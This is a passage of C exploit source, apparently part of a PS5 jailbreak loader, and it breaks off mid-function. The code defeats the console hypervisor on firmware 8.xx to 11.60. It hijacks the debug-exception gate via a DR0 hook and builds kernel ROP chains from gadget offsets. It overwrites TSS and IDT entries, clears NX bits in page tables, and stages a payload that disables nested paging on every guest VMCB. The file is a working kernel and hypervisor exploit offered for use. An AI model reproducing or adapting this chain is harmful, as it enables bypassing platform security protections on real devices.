#include "hv_defeat_1160.h"
#include "../shellcode_break_hv/break_hv.h"
#include "../shellcode_break_hv/break_hv_params.h"
#include "config.h"
#include "hv_defeat_13xx.h"
#include "loader_staging_1160.h"
#include "utils.h"
#include <machine/segments.h>
#include <machine/tss.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/cpuset.h>
#include <fcntl.h>
#include <unistd.h>

/*
 * 11.60 resume chain:
 *
 *   startup_mp DR0 hook -> AP payload at PA 0x3ffff000 -> disable NPT on all
 *   16 GameOS VMCBs -> stock wake path -> #GP/#SX ROP -> kernel wake blob.
 *
 * The DR0 carrier and the AP payload (shellcode_break_hv) are based on
 * Byepervisor. The #GP/#SX transfer is the same shape as 13.60: it copies the
 * wake blob from its prepare_resume() alias into the kernel code cave.
 */

#define FW_0800_RAW 0x08000044U
#define FW_0820_RAW 0x08200006U
#define FW_0840_RAW 0x08400005U
#define FW_0860_RAW 0x08600004U
#define FW_0900_RAW 0x09000045U
#define FW_0920_RAW 0x09200005U
#define FW_0940_RAW 0x09400008U
#define FW_0960_RAW 0x09600004U
#define FW_1000_RAW 0x10000046U
#define FW_1001_RAW 0x10010000U
#define FW_1020_RAW 0x10200006U
#define FW_1040_RAW 0x10400007U
#define FW_1060_RAW 0x10600006U
#define FW_1100_RAW 0x11000043U
#define FW_1120_RAW 0x11200005U
#define FW_1140_RAW 0x11400005U
#define FW_1160_RAW 0x11600005U
#define PS5_PRO_SOC_ID 0x840fd0
#define NCPU 16
#define TSS_STRIDE 0x68ULL
#define TSS_IST(ist) (0x24ULL + ((uint64_t)((ist) - 1) * 8ULL))

#define KH_USER_CS 0x43ULL
#define KH_USER_SS 0x3bULL
#define KH_RFLAGS_USER 0x202ULL
#define KH_DR7_BP0_EXEC 0x403ULL
#define KH_GATE_INTERRUPT 0xeULL

#define RC_RBP 0x20ULL
#define RC_RSP 0x28ULL
#define RC_RIP 0x38ULL
#define RC_DR7 0xa0ULL

#define AP_PAYLOAD_PAGE 0x3ffff000ULL
#define AP_COPY_SIZE 0x800ULL
#define HV_LOADER_PA_REGULAR 0x62800000ULL

#define CAVE_ORACLE_OFF 0x440ULL
#define CAVE_ARM_OFF 0x1000ULL
#define CAVE_ARM_CTX_OFF 0x100ULL
#define CAVE_ARM_CONT_OFF 0x200ULL
#define CAVE_FALLBACKS_OFF 0x1400ULL
#define CAVE_HANDLER_OFF 0x2400ULL
#define CAVE_AP_SOURCE_OFF 0x2800ULL
#define CAVE_SAVE_OFF 0x3000ULL
#define CAVE_STASH_OFF 0x3400ULL

#define IRET_OFF 0x20ULL
#define FRAME_OFF 0x28ULL
#define STACK_TOP_OFF 0x50ULL
#define FALLBACK_SIZE 0x100ULL

#define SAVE_STATE 0x00ULL
#define SAVE_GATE_LO 0x08ULL
#define SAVE_GATE_HI 0x10ULL
#define SAVE_ISTS 0x18ULL

#define STATE_ARMED 0x493950524F444152ULL /* "I9PRODAR" */
#define CHAIN_MARK 0x434841494E2D3031ULL  /* "CHAIN-01" */

/* 8.xx/9.xx caves are >= 0xD000 and carry their own wake blob (0x5E78);
 * 10.xx/11.xx share the <= 0x5000 blob. */
#define CODE_CAVE_CAPACITY_89 0x8000ULL
#define CODE_CAVE_CAPACITY_1011 0x5000ULL
#define code_cave_capacity() (fw >= 0x0800 && fw < 0x1000 ? CODE_CAVE_CAPACITY_89 \
                                                         : CODE_CAVE_CAPACITY_1011)

_Static_assert(CAVE_ARM_OFF + 0x400 <= CAVE_FALLBACKS_OFF,
               "DR0 arm overlaps fallbacks");
_Static_assert(CAVE_FALLBACKS_OFF + 15 * FALLBACK_SIZE <= CAVE_HANDLER_OFF,
               "fallbacks overlap handler");
_Static_assert(CAVE_HANDLER_OFF + 0x400 <= CAVE_AP_SOURCE_OFF,
               "handler overlaps AP source");
_Static_assert(CAVE_AP_SOURCE_OFF + AP_COPY_SIZE <= CAVE_SAVE_OFF,
               "AP source overlaps recovery state");
_Static_assert(CAVE_STASH_OFF + 0x100 <= 0x4000,
               "result stash exceeds resume cave");
_Static_assert(sizeof(break_hv_bin) <= AP_COPY_SIZE,
               "AP payload exceeds AP_COPY_SIZE");

static uint64_t kg(uint64_t offset) { return ktext + offset; }

/*
 * Pro carveout DMAP publishing.
 *
 * Viola (PS5 Pro) keeps the HV region at a high EFI-derived base
 * (e.g. 0x8E0000000) and only publishes the first few MiB into the
 * guest page tables. The AP payload runs under the kernel CR3 and
 * cannot read unpublished pages; any VMCB in the unpublished range
 * made break_hv fail closed on earlier loaders that just narrowed the
 * scan window.
 *
 * This helper publishes the whole HV heap window into the kernel DMAP as
 * 2 MiB entries, cloning the flags of a present neighbour PDE in the same
 * page directory. New present entries need no TLB shootdown: x86 keeps no
 * negative cache for absent entries, so the first walk after the write sees
 * them. It never touches pages outside [region+0x200000, region+0x1000000).
 */
static int dmap_pde_slot(uint64_t va, uint64_t *slot_out) {
  uint64_t table = cr3;

  for (int level = 0; level < 2; level++) {
    int shift = 39 - level * 9;
    uint64_t index = (va >> shift) & 0x1ff;
    uint64_t entry_addr = dmap + PAGE_PA(table) + index * 8;
    uint64_t entry = kread64(entry_addr);

    if (!PAGE_P(entry))
      return -1;
    /* A 1 GiB page at PDPT level leaves no page directory to edit. The
     * Pro carveout DMAP uses 2 MiB entries (the published/unpublished
     * hole is 2 MiB granular), so this only fires on an unexpected
     * layout - refuse instead of corrupting the entry. */
    if (level == 1 && PAGE_PS(entry))
      return -2;
    table = PAGE_PA(entry);
  }
  *slot_out = dmap + table + pmap_pde_index(va) * 8;
  return 0;
}

static void pro_progress(const char *step) {
  int fd = open("/mnt/usb0/pro_progress.txt", O_WRONLY | O_CREAT | O_APPEND, 0644);
  if (fd >= 0) {
    write(fd, step, strlen(step));
    write(fd, "\n", 1);
    fsync(fd);
    close(fd);
  }
  uart_puts(step);
  uart_putc('\n');
}

static void dump_pro_dmap_diag(uint64_t region) {
  /* Clear progress file at start of each run */
  int pfd = open("/mnt/usb0/pro_progress.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644);
  if (pfd >= 0) { write(pfd, "0-start\n", 8); fsync(pfd); close(pfd); }
  const char *path = "/mnt/usb0/pro_dmap_diag.bin";
  int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
  if (fd < 0) {
    notify("DIAG: cannot open %s\n", path);
    return;
  }

  /* Header: magic(8) region(8) cr3(8) dmap(8) fw(8) kit(8) pad(16) = 64B */
  uint64_t hdr[8] = {0x444D50445052304FULL /* "DMPD PR0O" */, region,
                      cr3, dmap, fw, linux_i.kit_type, 0, 0};
  write(fd, hdr, sizeof(hdr));

  notify("DIAG: region=%llx cr3=%llx dmap=%llx\n",
         (unsigned long long)region, (unsigned long long)cr3,
         (unsigned long long)dmap);

  /* For each 2 MiB slot in [region, region+0x1000000), dump:
   *   pa(8) pml4e(8) pdpte(8) pde(8) flags(8) pt_count(8) [pt0..ptN](8 each)
   * flags: bit0 = pml4 walk ok, bit1 = pdpt walk ok, bit2 = PDE present,
   *        bit3 = PDE is PS (2 MiB page), bit4 = PDE points to 4K PT. */
  for (uint64_t pa = region; pa < region + 0x1000000ULL; pa += 0x200000ULL) {
    uint64_t va = dmap + pa;
    uint64_t pml4e = 0, pdpte = 0, pde = 0;
    uint64_t flags = 0;
    uint64_t pt_count = 0;

    /* PML4 */
    uint64_t pml4_idx = (va >> 39) & 0x1ff;
    pml4e = kread64(dmap + PAGE_PA(cr3) + pml4_idx * 8);
    if (PAGE_P(pml4e)) {
      flags |= 1;
      /* PDPT */
      uint64_t pdpt_idx = (va >> 30) & 0x1ff;
      pdpte = kread64(dmap + PAGE_PA(pml4e) + pdpt_idx * 8);
      if (PAGE_P(pdpte) && !PAGE_PS(pdpte)) {
        flags |= 2;
        /* PDE */
        uint64_t pde_idx = (va >> 21) & 0x1ff;
        pde = kread64(dmap + PAGE_PA(pdpte) + pde_idx * 8);
        if (PAGE_P(pde)) {
          flags |= 4;
          if (PAGE_PS(pde))
            flags |= 8;
          else {
            flags |= 0x10;
            pt_count = 512;
          }
        }
      } else if (PAGE_P(pdpte) && PAGE_PS(pdpte)) {
        flags |= 0x20; /* 1 GiB page at PDPT level */
      }
    }

    /* entry record: pa, pml4e, pdpte, pde, flags, pt_count */
    uint64_t rec[6] = {pa, pml4e, pdpte, pde, flags, pt_count};
    write(fd, rec, sizeof(rec));

    /* If PDE points to a 4K PT, dump all 512 PT entries */
    if (pt_count == 512) {
      uint64_t pt_base = PAGE_PA(pde);
      uint64_t pt_buf[512];
      for (int i = 0; i < 512; i++)
        pt_buf[i] = kread64(dmap + pt_base + (uint64_t)i * 8);
      write(fd, pt_buf, sizeof(pt_buf));
    }

    const char *tag = "??";
    if (flags & 0x20) tag = "1G";
    else if (flags & 8) tag = "2M";
    else if (flags & 0x10) tag = "4K";
    else if (!(flags & 4)) tag = "NP";
    notify("  +%llx %s pde=%llx pa_pde=%llx\n",
           (unsigned long long)(pa - region), tag,
           (unsigned long long)pde,
           (unsigned long long)PAGE_PA(pde));
  }

  close(fd);
  notify("DIAG: wrote %s\n", path);
}

/* Read-only: find the first fully-accessible 2 MiB slot in the HV heap
 * window.  On Pro the HV's NPT blocks kernel access to the first few
 * slots (HV code/data live there).  Writing new PDEs or PTEs for those
 * ranges triggers an NPT fault and crashes.  So we don't touch page
 * tables at all — just find where the accessible range starts. */
static uint64_t find_pro_scan_start(uint64_t region) {
  const uint64_t lo = region + 0x200000ULL;
  const uint64_t hi = region + 0x1000000ULL;

  for (uint64_t pa = lo; pa < hi; pa += 0x200000ULL) {
    uint64_t slot;
    if (dmap_pde_slot(dmap + pa, &slot))
      continue;
    uint64_t pde = kread64(slot);
    if (PAGE_P(pde) && PAGE_PS(pde) && PAGE_PA(pde) == pa)
      return pa;
  }
  return 0;
}

static int offsets_present(void) {
  const uint64_t required[] = {
      env_offset.ACPIGBL_FACS,
      env_offset.IDT,
      env_offset.COMMON_TSS,
      env_offset.KERNEL_CODE_CAVE,
      env_offset.FUN_MEMCPY,
      env_offset.HV_MP_STARTUP_CALL,
      env_offset.MP_STARTUP_INIT_VECTOR,
      env_offset.DATA_CAVE,
      env_offset.GAD_ADD_RSP_28_POP_RBP_RET,
      env_offset.GAD_PIVOT_ADD_RSP28_RET,
      env_offset.GAD_IRETQ,
      env_offset.GAD_POP_RAX_RET,
      env_offset.GAD_POP_RCX_RET,
      env_offset.GAD_POP_RDI_RET,
      env_offset.GAD_POP_RSI_RET,
      env_offset.GAD_POP_RDX_RET,
      env_offset.GAD_POP_RSP_RET,
      env_offset.GAD_STORE_RDI8_RCX_RET,
      env_offset.GAD_SET_DR7_RET,
      env_offset.GAD_STORE_RCX_RAX_RET,
      env_offset.GAD_MOV_RAX_RDI_RET,
      env_offset.GAD_REP_MOVSB_RET,
      env_offset.GAD_CLD_RET,
      env_offset.GAD_RET_TRAMP,
      env_offset.GAD_DBREG_RESUME,
      env_offset.G_VBIOS,
      env_offset.FUN_TRANSMITTER_CONTROL,
      env_offset.FUN_MP3_INITIALIZE,
      env_offset.FUN_MP3_INVOKE,
      env_offset.HV_HANDLE_VMEXIT_PA,
  };

  uint32_t expected_raw = 0;

  switch (fw) {
  case 0x0800: expected_raw = FW_0800_RAW; break;
  case 0x0820: expected_raw = FW_0820_RAW; break;
  case 0x0840: expected_raw = FW_0840_RAW; break;
  case 0x0860: expected_raw = FW_0860_RAW; break;
  case 0x0900: expected_raw = FW_0900_RAW; break;
  case 0x0920: expected_raw = FW_0920_RAW; break;
  case 0x0940: expected_raw = FW_0940_RAW; break;
  case 0x0960: expected_raw = FW_0960_RAW; break;
  case 0x1000: expected_raw = FW_1000_RAW; break;
  case 0x1001: expected_raw = FW_1001_RAW; break;
  case 0x1020: expected_raw = FW_1020_RAW; break;
  case 0x1040: expected_raw = FW_1040_RAW; break;
  case 0x1060: expected_raw = FW_1060_RAW; break;
  case 0x1100: expected_raw = FW_1100_RAW; break;
  case 0x1120: expected_raw = FW_1120_RAW; break;
  case 0x1140: expected_raw = FW_1140_RAW; break;
  case 0x1160: expected_raw = FW_1160_RAW; break;
  default: return 0;
  }
  if (kernel_get_fw_version() != expected_raw)
    return 0;
  /* HV code cave PA is constant across all supported firmwares; the VMEXIT
   * handler is per firmware (audit F3). */
  if (env_offset.HV_CODE_CAVE_PA != 0x62806F00ULL)
    return 0;
  if (fw >= 0x0800 && fw < 0x0900) {
    if (env_offset.HV_HANDLE_VMEXIT_PA != 0x628457AEULL)
      return 0;
  } else if (fw == 0x0900 || fw == 0x0920 || fw == 0x0940) {
    if (env_offset.HV_HANDLE_VMEXIT_PA != 0x6284709EULL)
      return 0;
  } else if (fw == 0x0960) {
    if (env_offset.HV_HANDLE_VMEXIT_PA != 0x628470DEULL)
      return 0;
  } else if (fw >= 0x1000 && fw < 0x1050) {
    if (env_offset.HV_HANDLE_VMEXIT_PA != 0x62847488ULL)
      return 0;
  } else if (fw == 0x1060) {
    if (env_offset.HV_HANDLE_VMEXIT_PA != 0x628474A8ULL)
      return 0;
  } else if (env_offset.HV_HANDLE_VMEXIT_PA != 0x62847551ULL) {
    return 0;
  }
  for (size_t i = 0; i < sizeof(required) / sizeof(required[0]); i++)
    if (required[i] == 0)
      return 0;
  /* 8.xx/9.xx: STORE_RCX_RAX_RET has a pop rbp side effect that breaks the
   * #DB handler chain.  The clean mov [rdi],rax;ret alternative is mandatory. */
  if (fw < 0x1000 && !env_offset.GAD_STORE_RDI_RAX_RET)
    return 0;
  return 1;
}

static int pin_to_tss0(void) {
  uint64_t mask[2] = {0, 0};
  cpusetid_t set_id;

  if (cpuset(&set_id))
    return -1;
  mask[0] = 0xffff;
  if (cpuset_setaffinity(3, 3, set_id, 8, (const cpuset_t *)mask))
    return -1;

  /* On 11.60, scheduler CPU 15 uses COMMON_TSS slot zero. */
  mask[0] = 1ULL << 15;
  return cpuset_setaffinity(3, 1, -1, 0x10, (const cpuset_t *)mask);
}

static int walk_page(uint64_t va, int clear_nx) {
  uint64_t table = cr3;

  for (int level = 0; level < 4; level++) {
    int shift = 39 - level * 9;
    uint64_t index = (va >> shift) & 0x1ff;
    uint64_t entry_addr = dmap + PAGE_PA(table) + index * 8;
    uint64_t entry = kread64(entry_addr);

    if (!PAGE_P(entry))
      return -1;
    if (clear_nx && (entry & (1ULL << NX))) {
      entry &= ~(1ULL << NX);
      kwrite64(entry_addr, entry);
      if (kread64(entry_addr) != entry)
        return -1;
    }
    if (entry & (1ULL << NX))
      return -1;
    if (((level == 1 || level == 2) && PAGE_PS(entry)) || level == 3)
      return 0;
    table = PAGE_PA(entry);
  }
  return -1;
}

static int validate_wake_cave(size_t shellcode_len) {
  if (shellcode_len == 0 || shellcode_len > code_cave_capacity())
    return -1;

  /*
   * Do not read 11.60 kernel text while NPT is still on: NPT enforces its
   * execute-only mapping, so clearing the guest XO bit does not make it
   * readable. [0xD2B000, 0xD30000) is NOP padding in the 11.60 kernel, so
   * only check that every page of the cave is present and executable.
   */
  for (size_t off = 0; off < shellcode_len; off += 0x1000)
    if (walk_page(kg(env_offset.KERNEL_CODE_CAVE) + off, 0))
      return -1;
  return 0;
}

static uint64_t tss_ist_slot(uint64_t tss_base, int cpu, int ist) {
  return tss_base + (uint64_t)cpu * TSS_STRIDE + TSS_IST(ist);
}

static void gate_encode(uint64_t target, uint16_t selector, uint8_t ist,
                        uint64_t *lo, uint64_t *hi) {
  *lo = (target & 0xffffULL) | ((uint64_t)selector << 16) |
        ((uint64_t)(ist & 7) << 32) | (KH_GATE_INTERRUPT << 40) | (1ULL << 47) |
        (((target >> 16) & 0xffffULL) << 48);
  *hi = (target >> 32) & 0xffffffffULL;
}

static int verify_tss_layout(uint64_t tss_base, uint64_t saved[NCPU]) {
  uint64_t rsp0[NCPU];
  uint64_t ist4[NCPU];

  for (int cpu = 0; cpu < NCPU; cpu++) {
    uint64_t base = tss_base + (uint64_t)cpu * TSS_STRIDE;
    rsp0[cpu] = kread64(base + 0x04);
    ist4[cpu] = kread64(base + TSS_IST(4));
    saved[cpu] = kread64(tss_ist_slot(tss_base, cpu, 6));
    if ((rsp0[cpu] >> 47) != 0x1ffffULL || ist4[cpu] == 0 || saved[cpu] != 0)
      return -1;
    for (int prior = 0; prior < cpu; prior++)
      if (rsp0[cpu] == rsp0[prior] || ist4[cpu] == ist4[prior])
        return -1;
  }
  return 0;
}

static int restore_ists(uint64_t tss_base, const uint64_t saved[NCPU]) {
  for (int cpu = 0; cpu < NCPU; cpu++)
    kwrite64(tss_ist_slot(tss_base, cpu, 6), saved[cpu]);
  for (int cpu = 0; cpu < NCPU; cpu++)
    if (kread64(tss_ist_slot(tss_base, cpu, 6)) != saved[cpu])
      return -1;
  return 0;
}

static int chain_q(uint8_t *buf, size_t *off, size_t cap, uint64_t value) {
  if (*off + sizeof(value) > cap)
    return -1;
  memcpy(buf + *off, &value, sizeof(value));
  *off += sizeof(value);
  return 0;
}

static int chain_store(uint8_t *buf, size_t *off, size_t cap, uint64_t target,
                       uint64_t value) {
  return chain_q(buf, off, cap, kg(env_offset.GAD_POP_RDI_RET)) ||
         chain_q(buf, off, cap, target - 8) ||
         chain_q(buf, off, cap, kg(env_offset.GAD_POP_RCX_RET)) ||
         chain_q(buf, off, cap, value) ||
         chain_q(buf, off, cap, kg(env_offset.GAD_STORE_RDI8_RCX_RET));
}

/* 32-bit store for UART markers.  The generic STORE_RDI_RAX_RET gadget is
 * `mov [rdi], rax; ret` (8 bytes), and the Titania TX register is +0x4 with
 * CTRL at +0x8.  A qword store to TX therefore also writes 0 to CTRL and can
 * disable the transmitter.  9.x has a clean `mov [rdi], eax; ret`; use it so
 * 'C'/'R'/'M' only touch TX.  Other firmwares fall back to the old store. */
static int chain_store32(uint8_t *buf, size_t *off, size_t cap, uint64_t target,
                         uint64_t value) {
  if (!env_offset.GAD_STORE_RDI_EAX_RET)
    return chain_store(buf, off, cap, target, value);
  return chain_q(buf, off, cap, kg(env_offset.GAD_POP_RDI_RET)) ||
         chain_q(buf, off, cap, target) ||
         chain_q(buf, off, cap, kg(env_offset.GAD_POP_RAX_RET)) ||
         chain_q(buf, off, cap, value) ||
         chain_q(buf, off, cap, kg(env_offset.GAD_STORE_RDI_EAX_RET));
}

static int build_passthrough(uint8_t *stack, uint64_t stack_va) {
  uint64_t trampoline = stack_va + IRET_OFF;
  size_t off = STACK_TOP_OFF;

  memset(stack, 0, FALLBACK_SIZE);
  memcpy(stack + IRET_OFF, &(uint64_t){kg(env_offset.GAD_IRETQ)}, 8);
  return chain_q(stack, &off, FALLBACK_SIZE, kg(env_offset.GAD_POP_RSP_RET)) ||
         chain_q(stack, &off, FALLBACK_SIZE, trampoline);
}

static int build_arm(uint8_t *arm, uint64_t arm_va, uint64_t hook_target,
                     uint64_t selected_ist, uint64_t handler_top) {
  uint64_t ctx = arm_va + CAVE_ARM_CTX_OFF;
  uint64_t cont = arm_va + CAVE_ARM_CONT_OFF;
  size_t off = STACK_TOP_OFF;

  memset(arm, 0, 0x400);
  if (chain_q(arm, &off, 0x400, kg(env_offset.GAD_POP_RAX_RET)) ||
      chain_q(arm, &off, 0x400, hook_target) ||
      chain_q(arm, &off, 0x400, kg(env_offset.GAD_POP_RDI_RET)) ||
      chain_q(arm, &off, 0x400, ctx) ||
      chain_q(arm, &off, 0x400, kg(env_offset.GAD_DBREG_RESUME)) ||
      off > CAVE_ARM_CTX_OFF)
    return -1;

  memcpy(arm + CAVE_ARM_CTX_OFF + RC_RSP, &(uint64_t){cont - 8}, 8);
  memcpy(arm + CAVE_ARM_CTX_OFF + RC_RIP,
         &(uint64_t){kg(env_offset.GAD_RET_TRAMP)}, 8);
  memcpy(arm + CAVE_ARM_CTX_OFF + RC_DR7, &(uint64_t){KH_DR7_BP0_EXEC}, 8);

  off = CAVE_ARM_CONT_OFF;
  if (chain_q(arm, &off, 0x400, kg(env_offset.GAD_POP_RDI_RET)) ||
      chain_q(arm, &off, 0x400, selected_ist - 8) ||
      chain_q(arm, &off, 0x400, kg(env_offset.GAD_POP_RCX_RET)) ||
      chain_q(arm, &off, 0x400, handler_top) ||
      chain_q(arm, &off, 0x400, kg(env_offset.GAD_STORE_RDI8_RCX_RET)) ||
      chain_q(arm, &off, 0x400, kg(env_offset.GAD_IRETQ)))
    return -1;
  off += 5 * sizeof(uint64_t);
  return off <= 0x400 ? 0 : -1;
}

static int build_handler(uint8_t *handler, uint64_t handler_va,
                         uint64_t resume_cave, uint64_t db_gate,
                         uint64_t saved_gate_lo, uint64_t kernel_cr3) {
  uint64_t trampoline = handler_va + IRET_OFF;
  uint64_t payload_va = dmap + AP_PAYLOAD_PAGE;
  uint64_t oracle = resume_cave + CAVE_ORACLE_OFF;
  size_t save_addr_off, restore_rdi_off;
  size_t off = STACK_TOP_OFF;

  memset(handler, 0, 0x400);
  memcpy(handler + IRET_OFF, &(uint64_t){kg(env_offset.GAD_IRETQ)}, 8);

  /* On 8.xx/9.xx the STORE_RCX_RAX_RET gadget has a pop rbp that eats the
   * next chain slot.  Use the clean mov [rdi],rax;ret alternative there. */
  int use_rdi_store = env_offset.GAD_STORE_RDI_RAX_RET != 0;
  uint64_t save_pop = use_rdi_store ? kg(env_offset.GAD_POP_RDI_RET)
                                    : kg(env_offset.GAD_POP_RCX_RET);
  uint64_t save_gad = use_rdi_store ? kg(env_offset.GAD_STORE_RDI_RAX_RET)
                                    : kg(env_offset.GAD_STORE_RCX_RAX_RET);

  if (chain_q(handler, &off, 0x400, kg(env_offset.GAD_MOV_RAX_RDI_RET)) ||
      chain_q(handler, &off, 0x400, save_pop))
    return -1;
  save_addr_off = off;
  if (chain_q(handler, &off, 0x400, 0) ||
      chain_q(handler, &off, 0x400, save_gad) ||
      chain_store(handler, &off, 0x400, db_gate, saved_gate_lo) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_POP_RAX_RET)) ||
      chain_q(handler, &off, 0x400, 0) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_SET_DR7_RET)) ||
      chain_store(handler, &off, 0x400, oracle + 0x20, CHAIN_MARK))
    return -1;

  if (chain_q(handler, &off, 0x400, kg(env_offset.GAD_CLD_RET)) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_POP_RDI_RET)) ||
      chain_q(handler, &off, 0x400, payload_va) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_POP_RSI_RET)) ||
      chain_q(handler, &off, 0x400, resume_cave + CAVE_AP_SOURCE_OFF) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_POP_RCX_RET)) ||
      chain_q(handler, &off, 0x400, AP_COPY_SIZE) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_REP_MOVSB_RET)))
    return -1;

#define STORE_PARAM(offset, value)                                             \
  do {                                                                         \
    if (chain_store(handler, &off, 0x400, dmap + AP_PAYLOAD_PAGE + (offset),   \
                    (value)))                                                  \
      return -1;                                                               \
  } while (0)
  STORE_PARAM(0xf00, kg(env_offset.MP_STARTUP_INIT_VECTOR));
  STORE_PARAM(0xf08, dmap);
  STORE_PARAM(0xf10, oracle);
  /* The AP scanner derives its VMCB window from this. Pro consoles put the
   * HV carveout at an EFI-derived high base; regular keeps 0x62800000. */
  uint64_t hv_region_param = HV_LOADER_PA_REGULAR;
  if (linux_i.kit_type == KIT_RETAIL_PRO) {
    uint64_t derived = derive_h();
    if (derived)
      hv_region_param = derived;
  }
  STORE_PARAM(0xf18, hv_region_param);

  uint64_t scan_lo = hv_region_param + 0x200000ULL;
  uint64_t scan_hi = hv_region_param + 0x1000000ULL;
  /* hvmap960 measured the Viola 9.60 carveout: the mapped run is
   * 0x8e05f0000..0x8e2000000 (26 MB), so the regular 16 MB window truncates
   * 16 MB of mapped HV memory. Scan the whole mapped carveout on Pro. */
  if (linux_i.kit_type == KIT_RETAIL_PRO)
    scan_hi = hv_region_param + 0x2000000ULL;
  uint64_t skip_lo = 0, skip_hi = 0;
  if (linux_i.kit_type == KIT_RETAIL_PRO) {
    dump_pro_dmap_diag(hv_region_param);
    pro_progress("1-dump-done");
    uint64_t pro_start = find_pro_scan_start(hv_region_param);
    if (!pro_start) {
      pro_progress("FAIL-no-scan-start");
      notify("Pro: no accessible 2M DMAP slot in HV heap\n");
      return -1;
    }
    scan_lo = pro_start;
    pro_progress("2-scan-start-found");
    skip_lo = hv_region_param + HV_CODE_OFFSET_PRO;
    skip_hi = hv_region_param + HV_CODE_OFFSET_PRO + 0x200000ULL;
    pro_progress("3a-vtophys-scan_lo");
    uint64_t v1 = vtophys(dmap + scan_lo);
    pro_progress("3b-vtophys-scan_hi");
    uint64_t v2 = vtophys(dmap + scan_hi - 0x200000ULL);
    pro_progress("3c-vtophys-skip_lo");
    uint64_t v3 = skip_lo ? vtophys(dmap + skip_lo) : 1;
    pro_progress("3d-vtophys-vmexit");
    uint64_t v4 = vtophys(dmap + env_offset.HV_HANDLE_VMEXIT_PA +
                           hv_region_param + HV_CODE_OFFSET_PRO -
                           HV_LOADER_PA_REGULAR);
    pro_progress("3e-vtophys-cave");
    uint64_t v5 = vtophys(dmap + env_offset.HV_CODE_CAVE_PA +
                           hv_region_param + HV_CODE_OFFSET_PRO -
                           HV_LOADER_PA_REGULAR);
    pro_progress("3f-vtophys-all-done");
    if (!v1 || !v2 || !v3 || !v4 || !v5) {
      pro_progress("FAIL-vtophys");
      notify("Pro vtophys FAIL: %lx %lx %lx %lx %lx\n",
             v1, v2, v3, v4, v5);
      return -1;
    }
    pro_progress("4-vtophys-ok");
    if (skip_hi <= scan_lo) {
      skip_lo = 0;
      skip_hi = 0;
    }
    pro_progress("5-pre-store-params");
  }
  STORE_PARAM(0xf40, scan_lo);
  STORE_PARAM(0xf48, scan_hi);
  STORE_PARAM(0xf50, skip_lo);
  STORE_PARAM(0xf58, skip_hi);
  STORE_PARAM(0xf20, resume_cave + CAVE_STASH_OFF);
  STORE_PARAM(0xf28, payload_va);
  STORE_PARAM(0xf30, kernel_cr3);
  STORE_PARAM(0xf38, AP_MODE_1160);
#undef STORE_PARAM
  if (linux_i.kit_type == KIT_RETAIL_PRO)
    pro_progress("6-store-params-done");

  /* UART 'C' — carrier handler completed (proves DR0 fired during resume) */
  if (chain_store32(handler, &off, 0x400, dmap + 0xC1010104ULL, 'C'))
    return -1;

  if (chain_q(handler, &off, 0x400, kg(env_offset.GAD_POP_RDI_RET)))
    return -1;
  restore_rdi_off = off;
  if (chain_q(handler, &off, 0x400, 0) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_POP_RSI_RET)) ||
      chain_q(handler, &off, 0x400, payload_va) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_POP_RDX_RET)) ||
      chain_q(handler, &off, 0x400, kernel_cr3) ||
      chain_q(handler, &off, 0x400, kg(env_offset.GAD_POP_RSP_RET)) ||
      chain_q(handler, &off, 0x400, trampoline))
    return -1;

  memcpy(handler + save_addr_off, &(uint64_t){handler_va + restore_rdi_off}, 8);
  return 0;
}

__attribute__((noinline)) static void
arm_dr0_and_return(uint64_t db_gate, uint64_t gate_lo, uint64_t arm_ctx,
                   uint64_t return_frame) {
  uint64_t rsp, rbx, rbp, r12, r13, r14, r15;
  void *resume_label = &&resumed;

  __asm__ volatile("mov %%rsp,%0" : "=r"(rsp));
  __asm__ volatile("mov %%rbx,%0" : "=r"(rbx));
  __asm__ volatile("mov %%rbp,%0" : "=r"(rbp));
  __asm__ volatile("mov %%r12,%0" : "=r"(r12));
  __asm__ volatile("mov %%r13,%0" : "=r"(r13));
  __asm__ volatile("mov %%r14,%0" : "=r"(r14));
  __asm__ volatile("mov %%r15,%0" : "=r"(r15));

  kwrite64(arm_ctx + 0x00, r15);
  kwrite64(arm_ctx + 0x08, r14);
  kwrite64(arm_ctx + 0x10, r13);
  kwrite64(arm_ctx + 0x18, r12);
  kwrite64(arm_ctx + RC_RBP, rbp);
  kwrite64(arm_ctx + RC_RSP, return_frame - 7 * sizeof(uint64_t));
  kwrite64(arm_ctx + 0x30, rbx);
  kwrite64(arm_ctx + RC_RIP, kg(env_offset.GAD_RET_TRAMP));

  kwrite64(return_frame + 0x00, (uint64_t)resume_label);
  kwrite64(return_frame + 0x08, KH_USER_CS);
  kwrite64(return_frame + 0x10, KH_RFLAGS_USER);
  kwrite64(return_frame + 0x18, rsp);
  kwrite64(return_frame + 0x20, KH_USER_SS);

  kwrite64(db_gate, gate_lo);
  __asm__ volatile("pushfq\n\t"
                   "orq $0x100, (%%rsp)\n\t"
                   "popfq\n\t"
                   "nop\n\t"
                   :
                   :
                   : "memory", "cc");
resumed:
  return;
}

static int arm_startup_carrier(uint64_t resume_cave) {
  uint64_t tss_base = kg(env_offset.COMMON_TSS);
  uint64_t db_gate = kg(env_offset.IDT) + 16;
  uint64_t arm_va = resume_cave + CAVE_ARM_OFF;
  uint64_t handler_va = resume_cave + CAVE_HANDLER_OFF;
  uint64_t hook_target = kg(env_offset.HV_MP_STARTUP_CALL);
  uint64_t saved_gate_lo = kread64(db_gate);
  uint64_t saved_gate_hi = kread64(db_gate + 8);
  uint64_t gate_lo, gate_hi;
  uint64_t saved_ist[NCPU];
  uint8_t arm[0x400], handler[0x400], fallback[FALLBACK_SIZE];
  uint8_t staged[AP_COPY_SIZE], verify[0x400];

  if (break_hv_bin_len == 0 || break_hv_bin_len > sizeof(staged) ||
      kread64(resume_cave + CAVE_SAVE_OFF + SAVE_STATE) != 0)
    return -1;
  if (!((saved_gate_lo >> 47) & 1) || ((saved_gate_lo >> 32) & 7) != 4 ||
      verify_tss_layout(tss_base, saved_ist))
    return -2;

  gate_encode(kg(env_offset.GAD_PIVOT_ADD_RSP28_RET),
